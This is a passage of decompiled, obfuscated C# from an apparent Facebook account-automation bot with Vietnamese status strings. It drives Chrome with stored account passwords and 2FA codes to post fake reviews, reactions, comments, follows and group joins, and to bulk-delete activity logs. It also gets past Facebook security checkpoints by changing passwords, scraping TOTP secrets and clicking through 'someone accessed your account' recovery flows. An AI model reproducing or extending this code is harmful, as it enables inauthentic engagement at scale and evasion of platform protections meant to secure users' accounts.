	private int method_36(ref string F539BB0C, int FF9DBC12, string BB07852B, A00DA00E EA1D9BA0, GClass8 gclass8_0, string EA04FCA3)
	{
		method_123(FF9DBC12, BB07852B + GClass18.EB2AF72C("Đang") + " " + EA04FCA3 + "...");
		F539BB0C = EA1D9BA0.method_80();
		return 0;
	}

	private int method_37(int D736009C, string ADB3DC03, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_2)
	{
		method_123(D736009C, ADB3DC03 + GClass18.EB2AF72C("Đang") + " " + string_2 + "...");
		_ = a00DA00E_0.B809F40B() == "true";
		return 0;
	}

	private int method_38(ref int int_3, int DA925E0A, string E7365D14, A00DA00E a00DA00E_0, GClass8 gclass8_0, string EB9FF493)
	{
		int_3 = 0;
		method_123(DA925E0A, E7365D14 + GClass18.EB2AF72C("Đang") + " " + EB9FF493 + "...");
		try
		{
			string json = a00DA00E_0.EC39B39B("ActivePageProfile");
			JObject jObject = JObject.Parse(json);
			int_3 = Convert.ToInt32(jObject["countSuccess"]);
		}
		catch (Exception)
		{
		}
		return 0;
	}

	private int A0BC2A8D(ref string string_2, int int_3, string string_3, A00DA00E a00DA00E_0, GClass8 gclass8_0, string EB231F1B)
	{
		method_123(int_3, string_3 + GClass18.EB2AF72C("Đang") + " " + EB231F1B + "...");
		bool bool_ = gclass8_0.method_4("cbbTuyChon") == 0;
		string_2 = a00DA00E_0.method_89(bool_).ToString().ToLower();
		return 0;
	}

	private int method_39(int int_3, string string_2, A00DA00E A617672D, GClass8 E6181931, string string_3)
	{
		method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + " " + string_3 + "...");
		A617672D.method_91();
		return 0;
	}

	private int method_40(int C5153918, string D0862B81, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_2, string B7200791)
	{
		int num = 0;
		try
		{
			method_132(C5153918, "cUid");
			method_132(C5153918, "cPassword");
			method_132(C5153918, "cFa2");
			int minValue = gclass8_0.method_4("nudSoLuongFrom");
			int num2 = gclass8_0.method_4("nudSoLuongTo");
			gclass8_0.method_4("nudDelayFrom");
			gclass8_0.method_4("nudDelayTo");
			gclass8_0.method_4("typeReview");
			bool flag = gclass8_0.method_5("ckbTuDongXoaUid");
			string text = "";
			List<string> list = EAB8FD20(D63942B3[B7200791]);
			try
			{
				for (int num3 = E638E032.random_0.Next(minValue, num2 + 1); num < num3; a00DA00E_0.method_14("https://www.facebook.com/" + text + "/reviews/?ref=page_internal"), a00DA00E_0.method_40(1.0))
				{
					if (B7200791 != "" && !flag)
					{
						if (list.Count != 0)
						{
							text = list[E638E032.random_0.Next(0, list.Count)];
							list.Remove(text);
							continue;
						}
						break;
					}
					lock (D63942B3)
					{
						if (D63942B3[B7200791].Count == 0)
						{
							break;
						}
						text = D63942B3[B7200791][E638E032.random_0.Next(0, D63942B3[B7200791].Count)];
						D63942B3[B7200791].Remove(text);
						continue;
					}
				}
			}
			catch (Exception ex)
			{
				GClass6.smethod_57(null, ex.ToString());
				num = -1;
			}
			return num;
		}
		catch
		{
		}
		return num;
	}

	private int E1167AA9(int int_3, string string_2, A00DA00E a00DA00E_0, GClass8 F63A86AF, string string_3, string string_4)
	{
		a00DA00E_0.B33FF529();
		a00DA00E_0.method_48();
		int result = 0;
		try
		{
			string eEB1F13B = F63A86AF.method_1("txtLinkVideo");
			int bA38C = F63A86AF.method_4("nudTimeFrom");
			int f6183B = F63A86AF.method_4("nudTimeTo");
			bool flag = F63A86AF.method_5("ckbInteract");
			string string_5 = F63A86AF.method_1("typeReaction");
			bool flag2 = F63A86AF.method_5("ckbComment");
			F63A86AF.method_1("txtComment");
			bool flag3 = F63A86AF.method_5("ckbTuDongXoaNoiDung");
			bool flag4;
			bool flag5 = (flag4 = F63A86AF.method_5("ckbLapLaiTuongTac")) && F63A86AF.method_5("ckbLapLaiTuongTacInteract");
			bool flag6 = flag4 && F63A86AF.method_5("ckbLapLaiTuongTacComment");
			int num = F63A86AF.method_4("nudLapLaiTuongTacDelayFrom");
			int int_4 = F63A86AF.method_4("nudLapLaiTuongTacDelayTo");
			method_132(int_3, "cUid");
			method_132(int_3, "cPassword");
			method_132(int_3, "cFa2");
			int num2 = a00DA00E_0.D9AD2D17(bA38C, f6183B);
			string text = CC2153BC(eEB1F13B);
			a00DA00E_0.method_14("https://www.facebook.com/" + text);
			if (a00DA00E_0.method_28("[aria-label^=\"Play\"]", 10.0))
			{
				a00DA00E_0.method_17("[aria-label^=\"Play\"]");
				a00DA00E_0.method_40(2.0);
				if (!a00DA00E_0.method_28("[aria-label^=\"Write a comment\"]"))
				{
					a00DA00E_0.F51C9FAA("[aria-label=\"Leave a comment\"]");
					a00DA00E_0.method_40(2.0);
				}
				a00DA00E_0.FB967934("//*[@aria-label=\"Settings\"]");
				a00DA00E_0.method_40(1.0);
				int num3 = a00DA00E_0.F9AC8B01("//*[contains(text(),\"Quality\")]");
				for (int i = 0; i < num3; i++)
				{
					if (a00DA00E_0.E1A06100("(//*[contains(text(),\"Quality\")])[" + (i + 1) + "]"))
					{
						a00DA00E_0.FB967934("(//*[contains(text(),\"Quality\")])[" + (i + 1) + "]");
						a00DA00E_0.method_40(1.0);
						a00DA00E_0.F51C9FAA("//*[contains(text(),\"Quality\")]/parent::div/parent::div/child::*[last()]/child::*[last()]");
						a00DA00E_0.method_40(1.0);
						a00DA00E_0.FB967934("//*[@aria-label=\"Settings\"]");
						break;
					}
				}
				int tickCount = Environment.TickCount;
				method_123(int_3, string_2 + GClass18.EB2AF72C("Đang ") + string_3 + "...");
				int num4 = 0;
				int num5 = 0;
				while (true)
				{
					if ((flag && num4 == 0) || flag5)
					{
						method_123(int_3, string_2 + GClass18.EB2AF72C("Đang ") + string_3 + " " + GClass18.EB2AF72C("thả cảm xúc..."));
						string text2 = a00DA00E_0.method_50(string_5);
						a00DA00E_0.method_20("(//*[@aria-label=\"React\" or contains(@aria-label,\"reaction\")])[last()]");
						a00DA00E_0.FB967934("(//*[@aria-label=\"React\" or contains(@aria-label,\"reaction\")])[last()]");
						bool flag7;
						if (!(flag7 = a00DA00E_0.method_28(text2)))
						{
							string aA2F572D = "//*[@role=\"complementary\"]//*[(@aria-label=\"React\" or contains(@aria-label,\" reaction\")) and not(ancestor::*/@role=\"article\")]";
							a00DA00E_0.FB967934(aA2F572D);
							a00DA00E_0.method_40(2.0);
							flag7 = a00DA00E_0.method_28(text2);
						}
						if (flag7)
						{
							a00DA00E_0.method_40(2.0);
							a00DA00E_0.F51C9FAA("(" + text2 + ")[last()]");
							a00DA00E_0.method_40(2.0);
							num4++;
							a00DA00E_0.E49C4AB9(0, 0);
						}
					}
					if (flag2 && (num5 == 0 || flag6))
					{
						method_123(int_3, string_2 + GClass18.EB2AF72C("Đang ") + string_3 + " comment...");
						string text3 = "";
						if (flag3)
						{
							lock (F23BA29A)
							{
								if (F23BA29A[string_4].Count > 0)
								{
									text3 = F23BA29A[string_4].smethod_7();
									F23BA29A[string_4].Remove(text3);
								}
							}
						}
						else if (F23BA29A[string_4].Count > 0)
						{
							text3 = F23BA29A[string_4].smethod_7();
						}
						if (text3 != "")
						{
							a00DA00E_0.D4AB1315("[aria-label^=\"Write a comment\"]", text3);
							a00DA00E_0.method_40(1.0);
							a00DA00E_0.method_23("[aria-label^=\"Write a comment\"]");
							num5++;
						}
					}
					if (flag4)
					{
						int num6 = GClass6.F5939B1A(num, int_4);
						int num7 = 0;
						while (num7 < num6)
						{
							int num8 = (Environment.TickCount - tickCount) / 1000;
							if (num2 >= num8)
							{
								method_123(int_3, string_2 + GClass18.EB2AF72C("Đang ") + string_3 + ", còn " + (num2 - num8) + "s...");
								a00DA00E_0.method_40(1.0);
								num7++;
								continue;
							}
							goto end_IL_001e;
						}
					}
					else
					{
						int num9 = (Environment.TickCount - tickCount) / 1000;
						if (num2 < num9)
						{
							break;
						}
						method_123(int_3, string_2 + GClass18.EB2AF72C("Đang ") + string_3 + ", còn " + (num2 - num9) + "s...");
						a00DA00E_0.method_40(1.0);
					}
				}
			}
			end_IL_001e:;
		}
		catch
		{
		}
		a00DA00E_0.method_49();
		return result;
	}

	private int method_41(int int_3, string string_2, A00DA00E a00DA00E_0, GClass8 gclass8_0)
	{
		int num = gclass8_0.method_4("nudSoLuong");
		try
		{
			string format = "https://m.facebook.com/{0}/allactivity/?category_key=all&timestart={1}&timeend={2}";
			string arg = a00DA00E_0.method_16("return (document.cookie + ';').match(new RegExp('c_user=(.*?);'))[1]").ToString();
			string text = "";
			string text2 = "";
			string text3 = "";
			int i = 0;
			if (gclass8_0.method_5("ckbXoaThangNay"))
			{
				i = -1;
				num--;
			}
			for (; i < num; i++)
			{
				List<string> list = new List<string>();
				DateTime dateTime = DateTime.Now.AddMonths(-1 - i);
				DateTime dateTime2 = DateTime.Now.AddMonths(-i);
				text = GClass6.E386D9BE(new DateTime(dateTime.Year, dateTime.Month, 1)).ToString();
				text2 = GClass6.E386D9BE(new DateTime(dateTime2.Year, dateTime2.Month, 1)).ToString();
				text3 = string.Format(format, arg, text, text2);
				a00DA00E_0.method_14(text3);
				a00DA00E_0.method_40(1.0);
				if (!a00DA00E_0.method_28("[href*=\"allactivity/?category_key=trash\"]", 30.0))
				{
					continue;
				}
				method_123(int_3, string_2 + GClass18.EB2AF72C("Đang lấy link xóa tháng " + dateTime.Month + "..."));
				if (!a00DA00E_0.method_28("[id*=\"month_" + dateTime.Year + "_" + dateTime.Month + "_more\"]", 5.0))
				{
					continue;
				}
				for (int j = 0; j < 5; j++)
				{
					if (!a00DA00E_0.method_28("[id*=\"month_" + dateTime.Year + "_" + dateTime.Month + "_more\"]", 5.0))
					{
						break;
					}
					a00DA00E_0.method_19("[id*=\"month_" + dateTime.Year + "_" + dateTime.Month + "_more\"]");
					a00DA00E_0.method_40(1.0);
				}
				int num2 = Convert.ToInt32(a00DA00E_0.method_16("return document.querySelectorAll('[href*=\"activity_log/confirm_dialog\"]').length").ToString());
				for (int k = 0; k < num2; k++)
				{
					list.Add(a00DA00E_0.method_16("return document.querySelectorAll('[href*=\"activity_log/confirm_dialog\"]')[" + k + "].href").ToString());
				}
				for (int l = 0; l < list.Count; l++)
				{
					if (!E638E032.smethod_3())
					{
						method_123(int_3, string_2 + GClass18.EB2AF72C("Đang xóa (" + (l + 1) + "/" + list.Count + ") - Tháng " + dateTime.Month + "..."));
						a00DA00E_0.method_14(list[l]);
						a00DA00E_0.method_40(1.0);
						if (!a00DA00E_0.method_28("[rel=\"async-post\"]", 10.0))
						{
							continue;
						}
						a00DA00E_0.F51C9FAA("[rel=\"async-post\"]");
						a00DA00E_0.method_40(1.0);
						for (int m = 0; m < 20; m++)
						{
							if (a00DA00E_0.method_13() != list[l])
							{
								break;
							}
							a00DA00E_0.method_40(1.0);
						}
						a00DA00E_0.method_40(E638E032.random_0.Next(gclass8_0.method_4("nudDelayFrom"), gclass8_0.method_4("nudDelayTo")) + 1);
						continue;
					}
					return 0;
				}
			}
		}
		catch
		{
		}
		return 0;
	}

	private (bool isSuccess, string error, string rq) method_42(A00DA00E C19C578B, GClass8 gclass8_0)
	{
		string text = gclass8_0.method_1("id");
		string text2 = gclass8_0.method_1("reaction");
		bool flag = false;
		string text3 = "";
		string string_ = "[{\"name\":\"id\", \"value\":\"" + text + "\", \"type\":\"text\"},{\"name\":\"reaction\", \"value\":\"" + text2 + "\", \"type\":\"text\"}]";
		string json = C19C578B.EC39B39B("Reaction", string_);
		JObject jObject = JObject.Parse(json);
		if (!(flag = Convert.ToBoolean(jObject["success"])))
		{
			if (jObject["error"]!.ToString() != "fb_blocked" && C19C578B.method_94())
			{
				text3 += "fb_blocked";
			}
			else
			{
				string text4 = jObject["error"]!.ToString();
				string text5 = text4;
				if (text5 == "not_exist_post" || text5 == "not_exist_reaction_button")
				{
					text3 += "job_die";
				}
				text3 += jObject["error"]!.ToString();
			}
		}
		return (flag, text3, "");
	}

	private (bool isSuccess, string error, string rq) method_43(A00DA00E D62B88A5, GClass8 gclass8_0)
	{
		string text = gclass8_0.method_1("id");
		bool flag = false;
		string text2 = "";
		string string_ = "[{\"name\":\"id\", \"value\":\"" + text + "\", \"type\":\"text\"}]";
		string json = D62B88A5.EC39B39B("ShareWall", string_);
		JObject jObject = JObject.Parse(json);
		if (!(flag = Convert.ToBoolean(jObject["success"])))
		{
			if (jObject["error"]!.ToString() != "fb_blocked" && D62B88A5.method_94())
			{
				text2 += "fb_blocked";
			}
			else
			{
				string text3 = jObject["error"]!.ToString();
				string text4 = text3;
				if (text4 == "not_exist_post" || text4 == "not_exist_share_button")
				{
					text2 += "job_die";
				}
				text2 += jObject["error"]!.ToString();
			}
		}
		return (flag, text2, "");
	}

	private (bool isSuccess, string error, string rq) method_44(A00DA00E a00DA00E_0, GClass8 C816EA05)
	{
		string text = C816EA05.method_1("id");
		string text2 = C816EA05.method_1("content");
		bool flag = false;
		string text3 = "";
		string string_ = "[{\"name\":\"id\", \"value\":\"" + text + "\", \"type\":\"text\"},{\"name\":\"content\", \"value\":\"" + text2 + "\", \"type\":\"text\"}]";
		string json = a00DA00E_0.EC39B39B("Comment", string_);
		JObject jObject = JObject.Parse(json);
		if (!(flag = Convert.ToBoolean(jObject["success"])))
		{
			if (jObject["error"]!.ToString() != "fb_blocked" && a00DA00E_0.method_94())
			{
				text3 += "fb_blocked";
			}
			else
			{
				string text4 = jObject["error"]!.ToString();
				string text5 = text4;
				if (text5 == "not_exist_post" || text5 == "not_exist_comment_button")
				{
					text3 += "job_die";
				}
				text3 += jObject["error"]!.ToString();
			}
		}
		return (flag, text3, "");
	}

	private (bool isSuccess, string error, string rq) method_45(A00DA00E D9B48F1F, GClass8 FE95CAA7)
	{
		string text = FE95CAA7.method_1("id");
		bool flag = false;
		string text2 = "";
		string string_ = "[{\"name\":\"id\", \"value\":\"" + text + "\", \"type\":\"text\"}]";
		string json = D9B48F1F.EC39B39B("Follow", string_);
		JObject jObject = JObject.Parse(json);
		if (!(flag = Convert.ToBoolean(jObject["success"])))
		{
			if (jObject["error"]!.ToString() != "fb_blocked" && D9B48F1F.method_94())
			{
				text2 += "fb_blocked";
			}
			else
			{
				string text3 = jObject["error"]!.ToString();
				string text4 = text3;
				if (text4 == "not_exist_object" || text4 == "not_exist_follow_button")
				{
					text2 += "job_die";
				}
				text2 += jObject["error"]!.ToString();
			}
		}
		return (flag, text2, "");
	}

	private (bool isSuccess, string error, string rq) method_46(A00DA00E C4115B15, GClass8 gclass8_0)
	{
		string text = gclass8_0.method_1("id");
		bool flag = false;
		string text2 = "";
		string string_ = "[{\"name\":\"id\", \"value\":\"" + text + "\", \"type\":\"text\"}]";
		string json = C4115B15.EC39B39B("LikePage", string_);
		JObject jObject = JObject.Parse(json);
		if (!(flag = Convert.ToBoolean(jObject["success"])))
		{
			if (jObject["error"]!.ToString() != "fb_blocked" && C4115B15.method_94())
			{
				text2 += "fb_blocked";
			}
			else
			{
				string text3 = jObject["error"]!.ToString();
				string text4 = text3;
				if (text4 == "cant_get_page_id")
				{
					text2 += "job_die";
				}
				text2 += jObject["error"]!.ToString();
			}
		}
		return (flag, text2, "");
	}

	private (bool isSuccess, string error, string rq) method_47(A00DA00E A0A70C85, GClass8 gclass8_0)
	{
		string text = gclass8_0.method_1("id");
		bool flag = false;
		string text2 = "";
		string string_ = "[{\"name\":\"id\", \"value\":\"" + text + "\", \"type\":\"text\"}]";
		string json = A0A70C85.EC39B39B("JoinGroup", string_);
		JObject jObject = JObject.Parse(json);
		if (!(flag = Convert.ToBoolean(jObject["success"])))
		{
			if (jObject["error"]!.ToString() != "fb_blocked" && A0A70C85.method_94())
			{
				text2 += "fb_blocked";
			}
			else
			{
				string text3 = jObject["error"]!.ToString();
				string text4 = text3;
				if (text4 == "not_exist_object")
				{
					text2 += "job_die";
				}
				text2 += jObject["error"]!.ToString();
			}
		}
		return (flag, text2, "");
	}

	private (bool isSuccess, string error, string rq) DA22C19A(A00DA00E a00DA00E_0, GClass8 gclass8_0)
	{
		string text = gclass8_0.method_1("id");
		bool flag = false;
		string text2 = "";
		string string_ = "[{\"name\":\"id\", \"value\":\"" + text + "\", \"type\":\"text\"}]";
		string json = a00DA00E_0.EC39B39B("LikeComment", string_);
		JObject jObject = JObject.Parse(json);
		if (!(flag = Convert.ToBoolean(jObject["success"])))
		{
			if (jObject["error"]!.ToString() != "fb_blocked" && a00DA00E_0.method_94())
			{
				text2 += "fb_blocked";
			}
			else
			{
				string text3 = jObject["error"]!.ToString();
				string text4 = text3;
				if (text4 == "not_exist_like_button")
				{
					text2 += "job_die";
				}
				text2 += jObject["error"]!.ToString();
			}
		}
		return (flag, text2, "");
	}

	private int method_48(int B034BD29, string AC0453B6, A00DA00E EC2CB207, GClass8 F930F28D)
	{
		return 0;
	}

	private void method_49(int E7B5EF0A, string BC278898, A00DA00E a00DA00E_0)
	{
		try
		{
			if (a00DA00E_0 != null)
			{
				method_123(E7B5EF0A, BC278898 + "Close chrome...");
				a00DA00E_0.method_31();
				if (GClass21.smethod_0("configGeneral").method_5("ckbAddChromeIntoForm"))
				{
					fViewChrome.A43A6387.CE1BB2BA(a00DA00E_0.int_0);
				}
			}
		}
		catch
		{
		}
		if (GClass21.smethod_0("configInteractGeneral").method_5("ckbXoaCache"))
		{
			DAA13018(E7B5EF0A);
		}
	}

	private bool method_50(A00DA00E BBBE7728, int int_3, string C8384513, GClass8 gclass8_0 = null)
	{
		if (gclass8_0 == null)
		{
			gclass8_0 = new GClass8();
		}
		bool flag = gclass8_0.method_5("Unlock956");
		int num = gclass8_0.method_4("TypeUnlock956", 2);
		bool flag2 = gclass8_0.method_5("Unlock282");
		string text = "";
		string text2 = "[href*=\"facebook.com/security/2fac/setup/intro/\"]";
		string text3 = method_132(int_3, "cPassword");
		if (BBBE7728.method_28(text2))
		{
			if (!(text3 == ""))
			{
				BBBE7728.method_59(3);
				int num2 = 0;
				int num3 = 3;
				string text4 = "";
				int tickCount = Environment.TickCount;
				while (!BBBE7728.method_13().Contains("facebook.com/secured_action/block/"))
				{
					string text5 = BBBE7728.D817272A(0.0, new List<string> { "[type=\"submit\"]" });
					string text6 = text5;
					string text7 = text6;
					if (!(text7 == "[type=\"submit\"]"))
					{
						if (BBBE7728.method_28("[href=\"/\"]"))
						{
							if (num2 >= num3)
							{
								break;
							}
							num2++;
							BBBE7728.method_15();
						}
						else if (BBBE7728.C892B1B0())
						{
							goto IL_06dd;
						}
					}
					else if (BBBE7728.method_28("[href^=\"/security/2fac/setup/turn_off/\"]"))
					{
						if (text4 != "")
						{
							A5325FBA(int_3, "cFa2", text4, "fa2");
							return true;
						}
						if (BBBE7728.method_28("[href*=\"/security/2fac/setup/qrcode/generate/\"]"))
						{
							text5 = "[href*=\"/security/2fac/setup/qrcode/generate/\"]";
							string value = Regex.Match(BBBE7728.method_13(), "https://(.*?)facebook.com").Value;
							string text8 = BBBE7728.method_9(text5, "href");
							if (!text8.StartsWith("http"))
							{
								text8 = value + text8;
							}
							BBBE7728.method_14(text8);
						}
					}
					else if (BBBE7728.method_28("[name=\"pass\"]"))
					{
						if (BBBE7728.method_16("return document.querySelector('[data-sigil=\"marea\"] .mfsm').innerText").ToString() != "")
						{
							method_124(int_3, "Changed pass");
							method_123(int_3, C8384513 + GClass18.EB2AF72C("Mật khẩu không đúng!"));
							return false;
						}
						BBBE7728.D4AB1315("[name=\"pass\"]", text3);
						BBBE7728.method_40(2.0);
						BBBE7728.F51C9FAA("[name=\"save\"]");
					}
					else if (BBBE7728.method_28("[name=\"code\"]"))
					{
						string text9 = GClass6.smethod_62(text4);
						if (text9 == "")
						{
							break;
						}
						if (text9 != "")
						{
							BBBE7728.D4AB1315("[name=\"code\"]", text9);
							BBBE7728.method_40(1.0);
							BBBE7728.F51C9FAA("#submit_code_button");
							BBBE7728.method_40(2.0);
						}
					}
					else if (BBBE7728.method_28("[href^=\"otpauth://totp/ID:\"]"))
					{
						text5 = "[href^=\"otpauth://totp/ID:\"]";
						for (int i = 0; i < 3; i++)
						{
							text4 = BBBE7728.method_16("return document.querySelector('" + text5 + "').href.match(new RegExp('secret=(.*?)&'))[1]").ToString().Replace(" ", "");
							if (text4 != "")
							{
								break;
							}
							BBBE7728.F49F5326();
							BBBE7728.method_40(2.0);
						}
						if (text4 == "")
						{
							break;
						}
						BBBE7728.FB967934("#qr_confirm_button");
					}
					else if (BBBE7728.method_28("[href*=\"/security/2fac/setup/qrcode/generate/\"]"))
					{
						text5 = "[href*=\"/security/2fac/setup/qrcode/generate/\"]";
						string value2 = Regex.Match(BBBE7728.method_13(), "https://(.*?)facebook.com").Value;
						string text10 = BBBE7728.method_9(text5, "href");
						if (!text10.StartsWith("http"))
						{
							text10 = value2 + text10;
						}
						BBBE7728.method_14(text10);
					}
					else
					{
						text = BBBE7728.method_13();
						if (text.Contains("1501092823525282") || text.Contains("828281030927956") || (text.Contains("facebook.com/nt/screen/?params=") && text.Contains("checkpoint")))
						{
							goto IL_06dd;
						}
						if (BBBE7728.method_28("#MComposer,[name=\"xc_message\"]"))
						{
							if (text4 != "")
							{
								A5325FBA(int_3, "cFa2", text4, "fa2");
							}
							return true;
						}
						if (BBBE7728.method_28(text2))
						{
							BBBE7728.F51C9FAA(text2);
						}
						else if (BBBE7728.method_13().Contains("facebook.com/si/actor_experience/actor_gateway/nt/?flow_id=3510905325602174"))
						{
							BBBE7728.FB967934("[role=\"main\"] [role=\"button\"]");
						}
						else if (BBBE7728.method_28("#nux-nav-button,[href^=\"/a/nux/wizard/nav.php\"]"))
						{
							BBBE7728.F51C9FAA("#nux-nav-button,[href^=\"/a/nux/wizard/nav.php\"]");
						}
						else
						{
							BBBE7728.FB967934(text5);
						}
					}
					BBBE7728.method_40(2.0);
					if (Environment.TickCount - tickCount >= 300000)
					{
						break;
					}
				}
			}
			method_124(int_3, "Checkpoint: Bật 2FA");
			method_123(int_3, C8384513 + "Checkpoint: Bật 2FA");
			return false;
		}
		string string_ = "[name=\"password_new\"]";
		bool flag3;
		string text11;
		if (BBBE7728.method_28(string_))
		{
			flag3 = false;
			text11 = "";
			string string_2 = "[name=\"password_old\"]";
			string string_3 = "[name=\"password_confirm\"]";
			if (BBBE7728.method_28(string_2))
			{
				if (text3 == "")
				{
					goto IL_0688;
				}
				BBBE7728.D4AB1315(string_2, text3);
				BBBE7728.method_40(1.0);
			}
			text11 = GClass6.smethod_45(10);
			BBBE7728.D4AB1315(string_, text11);
			BBBE7728.method_40(1.0);
			BBBE7728.D4AB1315(string_3, text11);
			BBBE7728.method_40(1.0);
			BBBE7728.method_56();
			BBBE7728.method_23(string_3);
			int tickCount2 = Environment.TickCount;
			int num4 = 30;
			while (true)
			{
				if (!BBBE7728.C497E611(0) && BBBE7728.method_28(string_))
				{
					if ((BBBE7728.method_28(string_) && BBBE7728.C1A4FA34(string_) == "") || Environment.TickCount - tickCount2 > num4 * 1000)
					{
						break;
					}
					BBBE7728.method_40(1.0);
					continue;
				}
				flag3 = true;
				break;
			}
			goto IL_0688;
		}
		goto IL_06dd;
		IL_11e3:
		string text12;
		method_124(int_3, "Checkpoint: " + text12);
		method_123(int_3, C8384513 + "Checkpoint: " + text12);
		return false;
		IL_0688:
		if (flag3)
		{
			method_129(BBBE7728.String_2, "pass", int_3, "cPassword", text11);
			BBBE7728.String_3 = text11;
			return true;
		}
		method_124(int_3, "Checkpoint: Đổi pass");
		method_123(int_3, C8384513 + "Checkpoint: Đổi pass");
		return false;
		IL_06dd:
		text12 = "";
		int num5 = 0;
		if (flag && (BBBE7728.method_28("[href*=\"facebook.com/secure_account_learn_more\"]") || BBBE7728.method_28("[href=\"/help/117450615006715\"]") || BBBE7728.method_13().Contains("465803052217681")))
		{
			bool flag4;
			if (flag4 = method_52(BBBE7728, int_3, C8384513))
			{
				method_124(int_3, "Live");
				method_123(int_3, "Unlock checkpoint success!");
			}
			method_134(int_3, (!flag4) ? 1 : 2);
			return flag4;
		}
		if (BBBE7728.method_28("#checkpointButtonGetStarted-actual-button"))
		{
			BBBE7728.method_14("https://d.facebook.com/");
			if (!BBBE7728.method_28("[name=\"submit[Continue]\"]"))
			{
				BBBE7728.method_15();
			}
			string text13 = GClass6.smethod_44(6) + GClass6.smethod_45(4) + GClass6.smethod_44(5);
			if (GClass21.smethod_0("configGeneral").method_4("typePass") == 0)
			{
				text13 = GClass21.smethod_0("configGeneral").method_1("txtPass").smethod_1(2);
			}
			bool flag5 = false;
			int tickCount3 = Environment.TickCount;
			int num6 = 300;
			while (true)
			{
				string text14 = BBBE7728.D817272A(0.0, new List<string> { "[value=\"someone_accessed\"]", "[name=\"submit[Get Started]\"]", "[name=\"submit[Continue]\"]", "[name=\"new_cp\"]", "[name=\"code\"]", "[name=\"submit[Go to News Feed]\"]" });
				switch (text14)
				{
				case "[value=\"someone_accessed\"]":
					BBBE7728.FB967934(text14);
					BBBE7728.method_40(1.0);
					BBBE7728.F51C9FAA("[type=\"submit\"]");
					break;
				case "[name=\"submit[Continue]\"]":
					if (BBBE7728.method_28("[name=\"password_new\"]"))
					{
						BBBE7728.D4AB1315("[name=\"password_new\"]", text13);
						BBBE7728.method_40(1.0);
						method_129(BBBE7728.String_2, "pass", int_3, "cPassword", text13);
						BBBE7728.String_3 = text13;
						if (BBBE7728.method_28("[name=\"password_confirm\"]"))
						{
							BBBE7728.D4AB1315("[name=\"password_confirm\"]", text13);
							BBBE7728.method_40(1.0);
						}
						if (BBBE7728.method_28("[name=\"password_old\"]"))
						{
							if (flag5 && BBBE7728.method_16("return document.querySelector('[name=\"password_old\"]').value;").ToString() == "")
							{
								method_129(BBBE7728.String_2, "pass", int_3, "cPassword", text3);
								BBBE7728.String_3 = text3;
								method_124(int_3, "Changed pass");
								method_123(int_3, C8384513 + GClass18.EB2AF72C("Mật khẩu không đúng!"));
								return false;
							}
							flag5 = true;
							BBBE7728.D4AB1315("[name=\"password_old\"]", BBBE7728.String_3);
							BBBE7728.method_40(1.0);
						}
						BBBE7728.F51C9FAA(text14);
					}
					else if (!BBBE7728.F51C9FAA(text14))
					{
						BBBE7728.FB967934(text14);
					}
					break;
				case "[name=\"submit[Get Started]\"]":
					BBBE7728.F51C9FAA(text14);
					BBBE7728.method_40(2.0);
					BBBE7728.D38FD12D("[name=\"submit[Continue]\"][disabled]", 30);
					break;
				case "[name=\"submit[Go to News Feed]\"]":
					BBBE7728.F51C9FAA(text14);
					method_124(int_3, "Live");
					method_123(int_3, "Đăng nhập thành công!");
					return true;
				}
				if (Environment.TickCount - tickCount3 > num6 * 1000)
				{
					break;
				}
				BBBE7728.method_40(2.0);
			}
		}
		text = BBBE7728.method_13();
		if (text.Contains("facebook.com/checkpoint/588324129567771"))
		{
			if (BBBE7728.method_125())
			{
				method_124(int_3, "Live");
				method_123(int_3, "Unlock checkpoint success!");
			}
			else
			{
				text12 = "security";
			}
		}
		else if (text.Contains("checkpoint/disabled"))
		{
			text12 = "vhh";
		}
		else if (text.Contains("facebook.com/si/actor_experience/actor_gateway/nt") && BBBE7728.C3250D05(text) != 3)
		{
			BBBE7728.method_14("https://d.facebook.com/");
			if (!BBBE7728.method_13().Contains("checkpoint/disabled"))
			{
				goto IL_0df5;
			}
			text12 = "vhh";
		}
		else
		{
			if (text.Contains("828281030927956") || text.Contains("1501092823525282"))
			{
				goto IL_0df5;
			}
			if (BBBE7728.method_28("#SupportFormRow\\\\.382907505152522"))
			{
				text12 = "Change name";
			}
			else if (BBBE7728.method_28("[href=\"/help/117450615006715\"]"))
			{
				text12 = "login";
			}
			else
			{
				BBBE7728.method_59();
				if (!BBBE7728.method_13().Contains("checkpoint/disabled"))
				{
					goto IL_0df5;
				}
				text12 = "vhh";
			}
		}
		goto IL_11e3;
		IL_0df5:
		while (true)
		{
			num5++;
			text = BBBE7728.method_13();
			if (!text.Contains("facebook.com/si/actor_experience/actor_gateway/nt") || BBBE7728.C3250D05(text) != 3)
			{
				if (!text.Contains("checkpoint/disabled"))
				{
					if (!text.Contains("1501092823525282"))
					{
						if (!text.Contains("828281030927956"))
						{
							if (!BBBE7728.method_28("[name=\"verification_method\"]"))
							{
								if (num5 == 1)
								{
									if (BBBE7728.C3250D05() != 3)
									{
										BBBE7728.method_14("https://d.facebook.com/");
									}
									continue;
								}
								string text15 = BBBE7728.D817272A(5.0, new List<string> { "[name=\"email\"]", "#checkpoint_title" });
								if (!(text15 == "[name=\"email\"]"))
								{
									if (text15 == "#checkpoint_title")
									{
										if (BBBE7728.method_28("[name=\"submit[Go to Support Inbox]\"]"))
										{
											BBBE7728.F51C9FAA("[name=\"submit[Go to Support Inbox]\"]");
											BBBE7728.method_40(2.0);
											BBBE7728.method_15();
											BBBE7728.method_40(2.0);
											continue;
										}
										if (BBBE7728.method_28("#checkpointSubmitButton>[name=\"submit[Yes]\"]"))
										{
											BBBE7728.F51C9FAA("#checkpointSubmitButton>[name=\"submit[Yes]\"]");
											BBBE7728.method_40(2.0);
											if (BBBE7728.method_28("[name=\"new_password\"],[name=\"password_new\"]"))
											{
												string text16 = GClass6.smethod_75();
												BBBE7728.D4AB1315("[name=\"new_password\"],[name=\"password_new\"]", text16);
												A5325FBA(int_3, "cPassword", text16, "pass");
												BBBE7728.String_3 = text16;
												BBBE7728.method_40(1.0);
												BBBE7728.method_56();
												if (BBBE7728.method_28("[name=\"new_password\"],[name=\"password_new\"]"))
												{
													BBBE7728.method_23("[name=\"new_password\"],[name=\"password_new\"]");
												}
												BBBE7728.C497E611(30);
											}
											continue;
										}
										text12 = "login";
										break;
									}
									if (Regex.IsMatch(BBBE7728.method_5(), "/friends/") || BBBE7728.method_28("a[href*='/friends/']") || BBBE7728.method_13().Contains("facebook.com/home.php"))
									{
										method_124(int_3, "Live");
										method_123(int_3, "Đăng nhập thành công!");
										return true;
									}
